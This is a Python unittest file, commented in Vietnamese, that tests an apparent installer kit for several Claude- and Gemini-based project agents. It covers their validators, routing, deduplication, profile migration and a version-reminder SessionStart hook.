    def test_bao_cao_dat(self):
        loi, canh_bao = kiem_bao_cao.kiem(*kiem_bao_cao.doc(DL_KAREN / "bao-cao-dat.md"))
        self.assertEqual((loi, canh_bao), ([], []))

    def test_bao_cao_loi(self):
        loi, _ = kiem_bao_cao.kiem(*kiem_bao_cao.doc(DL_KAREN / "bao-cao-loi.md"))
        noi = "\n".join(loi)
        for y in ("thiếu tu_ngay", "trang_thai chỉ là", "tên trang", "thiếu mục", "không đúng thứ tự",
                  "có 5 dòng", "thiếu nhãn", "thiếu Nguồn", "giữ chỗ", "email"):
            self.assertIn(y, noi)
        self.assertEqual(im_lang(kiem_bao_cao.main, [str(DL_KAREN / "bao-cao-loi.md")])[0], 1)


class TestCaiDatDot3(CoRepoGia):
    def ho_so(self, them_giam_khao: str = "") -> Path:
        p0 = self.tam / "phase0"
        p0.mkdir(exist_ok=True)
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir(exist_ok=True)
        hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: true\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n  repo_prism: '{self.repo.as_posix()}'\n"
            "prism:\n  nhanh_sprint: sprint/2\n  lenh_import: 'import product'\n"
            "commit:\n  mau_subject: '<JIRA-KEY> <type>(<scope>): <tóm tắt>'\n"
            f"giam_khao:\n  nguong: 85\n{them_giam_khao}"
            "bot_bat:\n  vision: true\n  bot_prism: true\n  foreign_minister: true\n  karen: true\n"
            "  happy_hogan: true\n",
            encoding="utf-8")
        return hs

    def test_cai_dot_3(self):
        hs, home = self.ho_so("  model: claude-model-gia\n"), self.tam / "home"
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(rc, 0, ra)
        hh = self.tam / "du-an-gia-happy-hogan-giam-khao"
        noi = (hh / "CLAUDE.md").read_text(encoding="utf-8")
        self.assertIn("Happy Hogan", noi)
        self.assertNotIn("{{", noi)
        self.assertTrue((hh / "TRANG-THAI.md").is_file())
        for d in ("cham", "de-xuat-luat"):
            self.assertTrue((hh / d).is_dir(), d)
        self.assertEqual(json.loads((hh / ".claude/settings.json").read_text(encoding="utf-8")),
                         {"model": "claude-model-gia"})
        self.assertTrue((self.tam / "du-an-gia-foreign-minister" / "goi-ban-giao").is_dir())
        self.assertTrue((self.tam / "du-an-gia-karen-giu-so" / "bao-cao-tuan").is_dir())
        fm, karen = self.tam / "du-an-gia-foreign-minister", self.tam / "du-an-gia-karen-giu-so"
        for tm, ten in ((hh, "hh-cham-dac-ta"), (hh, "hh-cham-ban-giao"), (hh, "hh-tinh-diem"),
                        (hh, "fm-soat-dor"), (fm, "fm-goi-ban-giao"), (fm, "fm-question-pack"),
                        (karen, "karen-bao-cao-tuan")):
            self.assertTrue((tm / ".claude/skills" / ten / "SKILL.md").is_file(), ten)
        self.assertTrue((hh / ".claude/skills/hh-tinh-diem/rubric/dac-ta.yaml").is_file())
        # script của skill đã cài vẫn chạy được (rubric và bộ đọc story nằm đúng chỗ)
        kq = nap("tinh_diem_cai", hh / ".claude/skills/hh-tinh-diem/scripts/tinh_diem.py").tinh(
            tinh_diem.doc_yaml(DL_HH / "cham/2026-12-05-viec-a/vong-2.yaml"))
        self.assertEqual(kq.tong, 90.0)
        tc = nap("sinh_tc_cai", fm / ".claude/skills/fm-goi-ban-giao/scripts/sinh_tc.py")
        self.assertEqual(len(tc.sinh(tc.kiem_story.doc_story(DL_FM / "story-dat.md"))[0]), 2)
        # settings.json anh đã sửa thì không ghi đè
        (hh / ".claude/settings.json").write_text('{"model": "anh-chon"}', encoding="utf-8")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertIn("anh-chon", (hh / ".claude/settings.json").read_text(encoding="utf-8"))
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertEqual(rc, 0, ra)

    def test_model_mac_dinh_va_du_phong(self):
        hs, home = self.ho_so(), self.tam / "home"
        _, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        doc = lambda f: json.loads(f.read_text(encoding="utf-8"))["model"]  # noqa: E731
        self.assertEqual(doc(self.tam / "du-an-gia-happy-hogan-giam-khao/.claude/settings.json"), "claude-fable-5-2")
        self.assertEqual(doc(self.tam / "phase0/.claude/settings.json"), "opus")
        self.assertEqual(doc(self.tam / "du-an-gia-karen-giu-so/.claude/settings.json"), "sonnet")
        self.assertEqual(doc(self.repo / ".claude/settings.local.json"), "opus")
        self.assertEqual(git(self.repo, "status", "--porcelain"), "")          # settings.local.json bị exclude
        self.assertIn("chưa xác nhận tài khoản có claude-fable-5-2", ra)
        # tài khoản không có Fable → lùi về Opus, kiem báo rõ
        hs.write_text(hs.read_text(encoding="utf-8") + "model_co_san:\n  happy_hogan: khong\n", encoding="utf-8")
        _, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertIn("ĐANG DÙNG DỰ PHÒNG opus", ra)
        self.assertIn("file đang ghi 'claude-fable-5-2'", ra)                   # file cũ lệch hồ sơ
        self.assertIn("cùng opus", ra)                                         # Giám khảo trùng model Vision
        shutil.rmtree(self.tam / "du-an-gia-happy-hogan-giam-khao/.claude")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(doc(self.tam / "du-an-gia-happy-hogan-giam-khao/.claude/settings.json"), "opus")

    def test_mau_ho_so_co_khoi_dot_3(self):
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        self.assertEqual(cai_dat.lay(hs, "giam_khao.nguong"), 85)
        self.assertFalse(cai_dat.bot_bat(hs, "happy_hogan"))
        self.assertEqual(cai_dat.chon_model(hs, "happy_hogan")[0], "claude-fable-5-2")
        self.assertEqual(cai_dat.chon_model(hs, "foreign_minister"), ("sonnet", ""))
        for k in ("story.skill_du_an", "bao_cao_tuan.trang_bao_cao", "question_pack.dau_moi", "thu_muc.happy_hogan"):
            self.assertIsNotNone(cai_dat.lay(hs, k, None), k)


class TestDumE(unittest.TestCase):
    def test_hop_dong(self):
        loi, cb = kiem_hop_dong.kiem(*kiem_hop_dong.doc(DL / "dum-e/hop-dong-dat.md"))
        self.assertEqual((loi, cb), ([], []))
        loi, cb = kiem_hop_dong.kiem(*kiem_hop_dong.doc(DL / "dum-e/hop-dong-loi.md"))
        self.assertTrue(any("tên file sai dạng" in x for x in loi), loi)
        self.assertTrue(any("giữ chỗ" in x for x in loi), loi)
        self.assertTrue(any("Câu chữ đã duyệt trống" in x for x in cb), cb)

    def test_html(self):
        self.assertEqual(kiem_html.kiem_file(DL / "dum-e/2026-12-05_dang-nhap_v1.html"), ([], []))
        loi, cb = kiem_html.kiem_file(DL / "dum-e/Dang-Nhap-Loi.html")
        noi = " | ".join(loi)
        for y in ("tên file", "tài nguyên ngoài", "gọi mạng", "email", "số điện thoại", "căn cước"):
            self.assertIn(y, noi)
        self.assertTrue(any("CHƯA CÓ CÂU CHỮ" in x for x in cb))


class TestFriday(unittest.TestCase):
    def test_ban_tin(self):
        meta, than = kiem_ban_tin.doc(DL / "friday/ban-tin-dat.md")
        self.assertEqual(kiem_ban_tin.kiem(meta, than, ["ProjectSecret"]), ([], []))
        loi, cb = kiem_ban_tin.kiem(*kiem_ban_tin.doc(DL / "friday/ban-tin-loi.md"), ["projectsecret"])
        noi = " | ".join(loi)
        for y in ("den_ngay", "thiếu: Link", "(em suy luận)", "Xu hướng", "từ cấm"):
            self.assertIn(y, noi)
        self.assertTrue(any("so_muc" in x for x in cb))

    def test_chong_trung(self):
        van_ban = (DL / "friday/ban-tin-dat.md").read_text(encoding="utf-8")
        self.assertEqual(chong_trung.chuan_hoa("HTTPS://www.Example.org/tin-b/?utm_source=x&id=2#a"),
                         "https://example.org/tin-b?id=2")
        trung = chong_trung.kiem(van_ban, chong_trung.doc_lich_su(DL / "friday/da-gui.jsonl"))
        self.assertEqual([t for t, _, _ in trung], ["Nền tảng định danh X ra tính năng gộp tài khoản"])
        with tempfile.TemporaryDirectory() as tam:
            ls = Path(tam) / "da-gui.jsonl"
            shutil.copy(DL / "friday/da-gui.jsonl", ls)
            self.assertEqual(chong_trung.ghi(van_ban, ls), 1)
            self.assertEqual(chong_trung.ghi(van_ban, ls), 0)
            self.assertEqual(len(chong_trung.kiem(van_ban, chong_trung.doc_lich_su(ls))), 2)


class TestPepper(unittest.TestCase):
    def test_tong_hop(self):
        loi, cb = kiem_tong_hop.kiem(*kiem_tong_hop.doc(DL / "pepper-potts/tong-hop-dat.md"))
        self.assertEqual(loi, [])
        self.assertTrue(any("nhóm 1" in x for x in cb))
        loi, cb = kiem_tong_hop.kiem(*kiem_tong_hop.doc(DL / "pepper-potts/tong-hop-loi.md"))
        noi = " | ".join(loi)
        for y in ("thiếu mục", "nguồn kèm ngày", "trộn ý của bot", "mục 10", "Nguồn trống", "nối buổi", "email"):
            self.assertIn(y, noi)
        self.assertTrue(any("US-12" in x for x in cb))


class TestJarvis(unittest.TestCase):
    def setUp(self):
        self.bang = dinh_tuyen.doc_yaml(GOC / "bots/jarvis/skills/jarvis-nhan-viec/bang-dinh-tuyen.yaml")

    def test_dinh_tuyen(self):
        hs = {"bot_bat": {"pepper_potts": True, "karen": True}}
        kq = dinh_tuyen.dinh_tuyen("Tổng hợp biên bản họp BO hôm qua rồi ghi sổ quyết định", self.bang, hs)
        self.assertEqual([g.bot for g in kq][:2], ["pepper_potts", "karen"])
        self.assertTrue(all(not g.canh_bao for g in kq))
        # prototype luôn qua Vision; Dum-E chưa bật thì cảnh báo
        kq = dinh_tuyen.dinh_tuyen("dựng prototype màn đăng nhập", self.bang, {})
        self.assertEqual(kq[0].bot, "vision")
        self.assertTrue(any("Dum-E" in c for c in kq[0].canh_bao))
        # bot chưa bật
        kq = dinh_tuyen.dinh_tuyen("quét tin thị trường tuần này", self.bang, {})
        self.assertEqual(kq[0].bot, "friday")
        self.assertTrue(any("chưa bật" in c for c in kq[0].canh_bao))
        # "ui" không khớp nhầm trong chữ khác
        self.assertEqual(dinh_tuyen.dinh_tuyen("guide cho tuần sau", self.bang, {}), [])


class TestTony(unittest.TestCase):
    def test_soat_kit_repo_sach(self):
        loi, _ = soat_kit.soat(GOC)
        self.assertEqual(loi, [])

    def test_soat_kit_bat_loi(self):
        with tempfile.TemporaryDirectory() as tam:
            kit = Path(tam) / "kit"
            shutil.copytree(GOC / "guidelines", kit / "guidelines")
            shutil.copytree(GOC / "bots/jarvis", kit / "bots/jarvis")
            (kit / "bots/bot-la/skills/la-x").mkdir(parents=True)
            (kit / "bots/bot-la/skills/la-x/SKILL.md").write_text("---\nname: khac\n---\n", encoding="utf-8")
            (kit / "bots/bot-la/CLAUDE.md").write_text("Bot lạ\nlh a.b" + "@congty.vn `jarvis-khong-co`\n", encoding="utf-8")
            loi, _ = soat_kit.soat(kit)
            noi = " | ".join(loi)
            for y in ("thiếu LESSONS.md", "quy ước tên", "dòng đầu", "{{KIT}}", "khác tên thư mục",
                      "thiếu description", "jarvis-khong-co", "email"):
                self.assertIn(y, noi)

    def test_gom_bai_hoc(self):
        with tempfile.TemporaryDirectory() as tam:
            kit = Path(tam)
            dau = "| Ngày | Tình huống | Bài học | Đã thành luật ở đâu |\n|---|---|---|---|\n"
            for bot, dong in (("vision", "| 05/12 | brief | Kiểm vị trí nút hành động chính trước khi trình anh | |\n"),
                              ("dum-e-prototype-builder",
                               "| 06/12 | demo | Kiểm vị trí nút hành động chính trên prototype | |\n"
                               "| 06/12 | ABC-123 lỗi | Gọi số 0912" + "345678 | bots/x |\n")):
                (kit / "bots" / bot).mkdir(parents=True)
                (kit / "bots" / bot / "LESSONS.md").write_text(dau + dong, encoding="utf-8")
            ds = gom_bai_hoc.gom(kit)
            self.assertEqual(len(ds), 3)
            self.assertEqual(len([b for b in ds if not b.da_thanh_luat]), 2)
            self.assertEqual(len(gom_bai_hoc.nhom_giong(ds)), 1)
            lo = [x for b in ds for x in gom_bai_hoc.lo_du_lieu(b)]
            self.assertIn("ABC-123", lo)
            self.assertIn("0912" + "345678", lo)


class TestCaiDatDot4(CoRepoGia):
    def ho_so(self, them: str = "") -> Path:
        p0 = self.tam / "phase0"
        p0.mkdir(exist_ok=True)
        kit_tony = self.tam / "kit-tony"
        (kit_tony / "bots").mkdir(parents=True, exist_ok=True)
        git(kit_tony, "init", "-q")
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir(exist_ok=True)
        hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n  tony: '{kit_tony.as_posix()}'\n"
            "friday:\n  tu_cam: [ProjectSecret]\n" + them +
            "bot_bat:\n  vision: true\n  karen: true\n  dum_e: true\n  friday: true\n  pepper_potts: true\n"
            "  jarvis: true\n  tony: true\n",
            encoding="utf-8")
        return hs

    def test_cai_dot_4(self):
        hs, home = self.ho_so(), self.tam / "home"
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(rc, 0, ra)
        for thu_muc, con in (("dum-e-prototype-builder", ["prototype"]),
                             ("friday", ["ban-tin", "ban-tin-tuan", "research", "moodboard"]),
                             ("pepper-potts", ["tong-hop", "hop"]), ("jarvis", ["viec"])):
            tm = self.tam / f"du-an-gia-{thu_muc}"
            noi = (tm / "CLAUDE.md").read_text(encoding="utf-8")
            self.assertNotIn("{{", noi)
            self.assertTrue((tm / "TRANG-THAI.md").is_file(), thu_muc)
            for c in con:
                self.assertTrue((tm / c).is_dir(), f"{thu_muc}/{c}")
        fri = self.tam / "du-an-gia-friday"
        self.assertEqual((fri / "AGENTS.md").read_text(encoding="utf-8"), (fri / "CLAUDE.md").read_text(encoding="utf-8"))
        gem = (fri / "GEMINI.md").read_text(encoding="utf-8")                   # kit 1.4: chỉ trỏ, không nạp đôi
        self.assertIn("AGENTS.md", gem)
        self.assertLess(len(gem), 400)
        # hồ sơ cắt của Friday chỉ có khối friday và thư mục nó cần, không có thư mục Phase 0
        hs_fri = (home / ".claude/tony-agents/du-an-gia/ho-so/friday.yaml").read_text(encoding="utf-8")
        self.assertIn("ProjectSecret", hs_fri)
        self.assertNotIn("phase0", hs_fri)
        self.assertNotIn("bot_bat", hs_fri)
        self.assertFalse((fri / ".claude/settings.json").exists())               # Friday chạy Gemini
        self.assertTrue((home / ".agents/skills/friday-quet-tin/nguon.yaml").is_file())
        self.assertTrue((home / ".agents/skills/ban-giao-bot/SKILL.md").is_file())
        doc = lambda f: json.loads(f.read_text(encoding="utf-8"))["model"]  # noqa: E731
        self.assertEqual(doc(self.tam / "du-an-gia-dum-e-prototype-builder/.claude/settings.json"), "opus")
        self.assertEqual(doc(self.tam / "du-an-gia-pepper-potts/.claude/settings.json"), "opus")
        self.assertEqual(doc(self.tam / "du-an-gia-jarvis/.claude/settings.json"), "opus")  # retro 07/12/2026: Jarvis lên Opus
        kit_tony = self.tam / "kit-tony"
        self.assertIn("Tony (bot)", (kit_tony / "CLAUDE.local.md").read_text(encoding="utf-8"))
        self.assertEqual(doc(kit_tony / ".claude/settings.local.json"), "claude-fable-5-2")
        self.assertNotIn("CLAUDE.local.md", git(kit_tony, "status", "--porcelain", "--untracked-files=all"))
        tm = lambda t: self.tam / f"du-an-gia-{t}"  # noqa: E731
        for goc, ten in ((tm("dum-e-prototype-builder"), "dume-hop-dong-dung"),
                         (tm("dum-e-prototype-builder"), "dume-dung-prototype"),
                         (tm("dum-e-prototype-builder"), "dume-tu-nghiem-thu"),
                         (tm("pepper-potts"), "pepper-tong-hop-yeu-cau"), (tm("pepper-potts"), "pepper-chuan-bi-hop"),
                         (tm("jarvis"), "jarvis-nhan-viec"), (tm("jarvis"), "jarvis-dieu-phoi"),
                         (kit_tony, "tony-ra-bai-hoc"), (kit_tony, "tony-dung-bot"), (kit_tony, "tony-soat-doi"),
                         (self.tam / "phase0", "vision-giao-prototype")):
            self.assertTrue((goc / ".claude/skills" / ten / "SKILL.md").is_file(), ten)
            self.assertFalse((home / ".claude/skills" / ten).exists(), ten)
        self.assertFalse((tm("friday") / ".claude/skills").exists())             # Friday Gemini: ~/.agents/skills
        self.assertEqual(sorted(p.name for p in (home / ".claude/skills").iterdir()), ["ban-giao-bot"])
        self.assertIn(".claude/skills/", (kit_tony / ".git/info/exclude").read_text(encoding="utf-8"))
        # script của skill đã cài chạy được ở chỗ mới
        dt = nap("dinh_tuyen_cai", tm("jarvis") / ".claude/skills/jarvis-nhan-viec/scripts/dinh_tuyen.py")
        self.assertTrue(dt.BANG_MAC_DINH.is_file())
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertEqual(rc, 0, ra)
        self.assertIn("Jarvis: đủ 3 bot", ra)

    def test_friday_du_phong_claude_va_kiem(self):
        hs, home = self.ho_so("  agent: claude\nprototype:\n  duong: sai\n"), self.tam / "home"
        hs.write_text(hs.read_text(encoding="utf-8").replace("friday:\n  tu_cam: [ProjectSecret]\n  agent: claude",
                                                             "friday:\n  agent: claude\n  tu_cam: [ProjectSecret]"),
                      encoding="utf-8")
        self.assertEqual(cai_dat.chon_model(cai_dat.doc_ho_so(hs), "friday")[0], "sonnet")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertTrue((self.tam / "du-an-gia-friday/.claude/settings.json").is_file())
        self.assertFalse((home / ".agents").exists())
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertEqual(rc, 1)                                                 # prototype.duong sai
        self.assertIn("Prototype: đường design", ra)

    def test_mau_ho_so_co_khoi_dot_4(self):
        hs = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        for bot in ("dum_e", "friday", "pepper_potts", "jarvis", "tony"):
            self.assertFalse(cai_dat.bot_bat(hs, bot), bot)
            self.assertIsNotNone(cai_dat.lay(hs, f"thu_muc.{bot}", None), bot)
        self.assertEqual(cai_dat.chon_model(hs, "friday"), ("agy", ""))
        self.assertEqual(cai_dat.chon_model(hs, "tony"), ("claude-fable-5-2", ""))
        self.assertEqual(cai_dat.lay(hs, "prototype.skill_dung"), "ui-ux-pro-max")
        self.assertEqual(len(cai_dat.lay(hs, "friday.linh_vuc")), 4)
        self.assertEqual(cai_dat.thu_muc_bot(hs, "tony"), cai_dat.KIT)


class TestSkillHopLe(unittest.TestCase):
    def test_moi_skill_co_front_matter(self):
        for f in GOC.glob("**/skills/*/SKILL.md"):
            dau = f.read_text(encoding="utf-8").split("---")
            self.assertGreaterEqual(len(dau), 3, f)
            self.assertIn(f"name: {f.parent.name}", dau[1], f)
            self.assertIn("description:", dau[1], f)


orca_bot = nap("orca_bot", GOC / "kit/orca_bot.py")


class TestOrcaBot(unittest.TestCase):
    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        p0 = self.tam / "phase0"
        p0.mkdir()
        self.hs = self.tam / "du-an-gia.yaml"
        self.hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n"
            "bot_bat:\n  jarvis: true\n  friday: true\n  foreign_minister: true\n  pepper_potts: false\n"
            "orca_bot: [jarvis, friday, foreign_minister, pepper_potts]\n", encoding="utf-8")
        self.bots = self.tam / "orca-bots"

    def nha(self, thu_muc: str, ten: str, soul: str) -> Path:
        n = self.bots / thu_muc
        n.mkdir(parents=True)
        (n / "bot.json").write_text(json.dumps({"id": thu_muc, "name": ten}), encoding="utf-8")
        (n / "SOUL.md").write_text(soul, encoding="utf-8")
        return n

    def chay(self, *them):
        return im_lang(orca_bot.main, ["--ho-so", str(self.hs), "--thu-muc-bots", str(self.bots),
                                       "--home", str(self.tam / "home"), *them])

    def test_mau_soul_dien_du_va_doan_dau_la_mo_ta(self):
        hs = cai_dat.doc_ho_so(self.hs)
        for bot in orca_bot.ORCA_BOT_HO_TRO:
            soul = orca_bot.sinh_soul(hs, bot)
            self.assertNotIn("{{", soul, bot)
            self.assertTrue(soul.startswith("# "), bot)                    # không để ghi chú mẫu ở đầu
            self.assertIn(orca_bot.ten_hien_thi(bot), orca_bot.doan_dau(soul), bot)
            self.assertLessEqual(len(orca_bot.doan_dau(soul)), 1000, bot)  # vừa ô Identity của Orca
            self.assertIn(cai_dat.thu_muc_bot(hs, bot).as_posix(), soul, bot)
        self.assertIn("/AGENTS.md", orca_bot.sinh_soul(hs, "friday"))

    def test_ke_hoach_roi_ghi_that(self):
        starter = "# Jarvis\n\nDescribe Jarvis here: what it is for, how it talks, and what it must never do.\n"
        jarvis = self.nha("jarvis", "Jarvis", starter)
        fm = self.nha("foreign-minister", "foreign minister", "# FM\n\nBản anh tự viết.\n")
        rc, ra = self.chay()
        self.assertEqual(rc, 0, ra)
        self.assertIn("KẾ HOẠCH", ra)
        self.assertEqual((jarvis / "SOUL.md").read_text(encoding="utf-8"), starter)
        self.assertIn("Friday: chưa thấy bot", ra)
        self.assertIn("Pepper Potts: đang tắt", ra)
        rc, ra = self.chay("--that")
        self.assertEqual(rc, 0, ra)
        self.assertIn(orca_bot.DAU_SINH_SOUL, (jarvis / "SOUL.md").read_text(encoding="utf-8"))
        self.assertEqual(list(jarvis.glob("SOUL.truoc-kit-*")), [])          # bản khởi đầu của Orca không cần lưu
        self.assertEqual(len(list(fm.glob("SOUL.truoc-kit-*"))), 1)         # bản anh viết được giữ lại
        rc, ra = self.chay("--that")
        self.assertIn("giữ nguyên", ra)

    def test_bot_chua_ho_tro(self):
        self.hs.write_text(self.hs.read_text(encoding="utf-8").replace("pepper_potts]", "vision]"), encoding="utf-8")
        rc, ra = self.chay()
        self.assertEqual(rc, 1)
        self.assertIn("vision", ra)

    def test_mau_ho_so_co_orca_bot(self):
        self.assertEqual(cai_dat.lay(cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml"), "orca_bot", None), [])



class TestPhienBan(unittest.TestCase):
    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.tam, ignore_errors=True)

    def test_version_khop_muc_dau_changelog(self):
        pb = phien_ban.doc_phien_ban(GOC)
        muc = phien_ban.changelog(GOC, "0", pb)
        self.assertTrue(muc)
        self.assertEqual(muc[0][0], pb)
        for _, nd in muc:
            for dong in ("**Hồ sơ:**", "**Mở chat mới:**", "**Anh làm tay:**"):
                self.assertIn(dong, nd)

    def test_changelog_chi_lay_khoang_giua(self):
        log = "# Nhật ký\n\n## 1.2 — x\n\nc\n\n## 1.1 — x\n\nb\n\n## 1.0 — x\n\na\n"
        self.assertEqual([p for p, _ in phien_ban.changelog(GOC, "1.0", "1.2", van_ban=log)], ["1.2", "1.1"])
        self.assertEqual(phien_ban.changelog(GOC, "1.2", "1.2", van_ban=log), [])
        self.assertLess(phien_ban.so("1.9"), phien_ban.so("1.10"))

    def test_them_hook_giu_cai_dat_khac_va_khong_nhan_doi(self):
        s = self.tam / "settings.json"
        cu = {"model": "opus", "hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": "echo anh"}]}],
                                         "Stop": [{"hooks": [{"type": "command", "command": "echo dung"}]}]}}
        s.write_text(json.dumps(cu), encoding="utf-8")
        self.assertIn("thêm hook", phien_ban.them_hook(s, "py phien_ban.py nhac", False))
        self.assertEqual(json.loads(s.read_text(encoding="utf-8")), cu)          # xem trước không ghi
        phien_ban.them_hook(s, "py phien_ban.py nhac", True)
        phien_ban.them_hook(s, "py2 phien_ban.py nhac", True)                    # đổi python: thay, không thêm
        moi = json.loads(s.read_text(encoding="utf-8"))
        self.assertEqual(moi["model"], "opus")
        self.assertEqual(moi["hooks"]["Stop"], cu["hooks"]["Stop"])
        lenh = [h["command"] for n in moi["hooks"]["SessionStart"] for h in n["hooks"]]
        self.assertEqual(lenh, ["echo anh", "py2 phien_ban.py nhac"])
        self.assertIn("giữ nguyên", phien_ban.them_hook(s, "py2 phien_ban.py nhac", True))
        self.assertEqual(json.loads((self.tam / "settings.json.truoc-tony-agents").read_text(encoding="utf-8")), cu)

    def test_them_hook_json_hong_thi_khong_dong_vao(self):
        s = self.tam / "settings.json"
        s.write_text("{hỏng", encoding="utf-8")
        self.assertTrue(phien_ban.them_hook(s, "x phien_ban.py nhac", True).startswith("CẢNH BÁO"))
        self.assertEqual(s.read_text(encoding="utf-8"), "{hỏng")

    def test_nhac_chi_trong_thu_muc_bot_va_khi_lech(self):
        kit, home, bot = self.tam / "kit", self.tam / "home", self.tam / "du-an-vision"
        (bot / "con").mkdir(parents=True)
        kit.mkdir()
        (kit / "VERSION").write_text("1.1\n", encoding="utf-8")
        phien_ban.ghi_da_cai(home, "da", phien_ban="1.0", kit=kit.as_posix(), thu_muc=[bot.resolve().as_posix()],
                             ho_so="/hs.yaml", python="python3")
        cau = phien_ban.nhac(home, bot / "con")
        self.assertIn("1.0", cau)
        self.assertIn("1.1", cau)
        self.assertIn("cap_nhat.py --ho-so /hs.yaml --that", cau)
        self.assertEqual(phien_ban.nhac(home, self.tam), "")                    # ngoài thư mục bot: im lặng
        phien_ban.ghi_da_cai(home, "da", phien_ban="1.1")
        self.assertEqual(phien_ban.nhac(home, bot), "")                          # đã cài đúng bản
        phien_ban.ghi_da_cai(home, "da", thu_muc=[], thu_muc_orca=[bot.resolve().as_posix()], phien_ban="1.0")
        self.assertIn("1.1", phien_ban.nhac(home, bot))                          # nhà Orca Bot cũng được nhắc

    def test_hook_khong_bao_gio_loi(self):
        from unittest import mock
        with mock.patch("sys.stdin", io.StringIO('{"cwd": "/"}')):
            rc, ra = im_lang(phien_ban.main, ["nhac", "--home", str(self.tam / "khong-co")])
        self.assertEqual((rc, ra), (0, ""))


class TestMigrateHoSo(unittest.TestCase):
    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.hs = self.tam / "ho-so" / "da.yaml"
        self.hs.parent.mkdir()

    def tearDown(self):
        shutil.rmtree(self.tam, ignore_errors=True)

    def test_nang_ban_0_giu_chu_thich_va_sao_luu(self):
        goc = "# hồ sơ của anh\n# dòng hai\n\ndu_an: da   # mã\nthu_muc:\n  phase0: '/x'\n"
        self.hs.write_text(goc, encoding="utf-8")
        rc, bao = migrate_ho_so.migrate(self.hs, that=False)
        self.assertEqual(rc, 0)
        self.assertEqual(self.hs.read_text(encoding="utf-8"), goc)              # xem trước không ghi
        rc, bao = migrate_ho_so.migrate(self.hs, that=True)
        moi = self.hs.read_text(encoding="utf-8")
        self.assertTrue(moi.startswith("# hồ sơ của anh\n# dòng hai\n\nphien_ban_ho_so: 1"))
        self.assertIn("du_an: da   # mã", moi)
        hs = cai_dat.doc_ho_so(self.hs)
        self.assertEqual(hs["phien_ban_ho_so"], migrate_ho_so.PHIEN_BAN_HO_SO)
        self.assertEqual(hs["du_an"], "da")
        self.assertEqual([p.read_text(encoding="utf-8") for p in (self.tam / "ho-so" / "_cu").iterdir()], [goc])
        rc, bao = migrate_ho_so.migrate(self.hs, that=True)
        self.assertIn("giữ nguyên", bao[0])

    def test_ho_so_moi_hon_kit_thi_dung(self):
        self.hs.write_text("phien_ban_ho_so: 99\ndu_an: da\n", encoding="utf-8")
        rc, bao = migrate_ho_so.migrate(self.hs, that=True)
        self.assertEqual(rc, 1)
        self.assertIn("99", bao[0])

    def test_moi_ban_deu_co_buoc(self):
        self.assertEqual(sorted(migrate_ho_so.BUOC), list(range(migrate_ho_so.PHIEN_BAN_HO_SO)))
        mau = cai_dat.doc_ho_so(GOC / "profiles/_mau/ho-so-du-an.yaml")
        self.assertEqual(mau["phien_ban_ho_so"], migrate_ho_so.PHIEN_BAN_HO_SO)


class TestCaiGhiDauVaHook(CoRepoGia):
    def ho_so(self, them: str = "") -> Path:
        p0 = self.tam / "phase0"
        p0.mkdir(exist_ok=True)
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir(exist_ok=True)
        hs.write_text(f"{them}du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
                      f"thu_muc:\n  phase0: '{p0.as_posix()}'\n"
                      "bot_bat:\n  vision: true\n  karen: true\n", encoding="utf-8")
        return hs

    def test_cai_ghi_dau_hook_va_thu_muc_bai_hoc(self):
        hs, home = self.ho_so("phien_ban_ho_so: 1\n"), self.tam / "home"
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home)])
        self.assertIn("ghi dấu", ra)
        self.assertIn("thêm hook", ra)
        self.assertFalse((home / ".claude/settings.json").exists())
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(rc, 0, ra)
        dau = phien_ban.doc_da_cai(home, "du-an-gia")
        self.assertEqual(dau["phien_ban"], phien_ban.doc_phien_ban(GOC))
        self.assertEqual(dau["bot"], ["Vision", "Karen · Giữ sổ"])
        self.assertIn((self.tam / "phase0").resolve().as_posix(), dau["thu_muc"])
        self.assertIn((self.tam / "du-an-gia-karen-giu-so").resolve().as_posix(), dau["thu_muc"])
        cfg = json.loads((home / ".claude/settings.json").read_text(encoding="utf-8"))
        self.assertIn("phien_ban.py\" nhac", cfg["hooks"]["SessionStart"][0]["hooks"][0]["command"])
        bai_hoc = self.tam / "du-an-gia-bai-hoc"
        self.assertTrue(bai_hoc.is_dir())
        karen = (self.tam / "du-an-gia-karen-giu-so" / "CLAUDE.md").read_text(encoding="utf-8")
        self.assertIn(f"{bai_hoc.as_posix()}/karen-giu-so.md", karen)
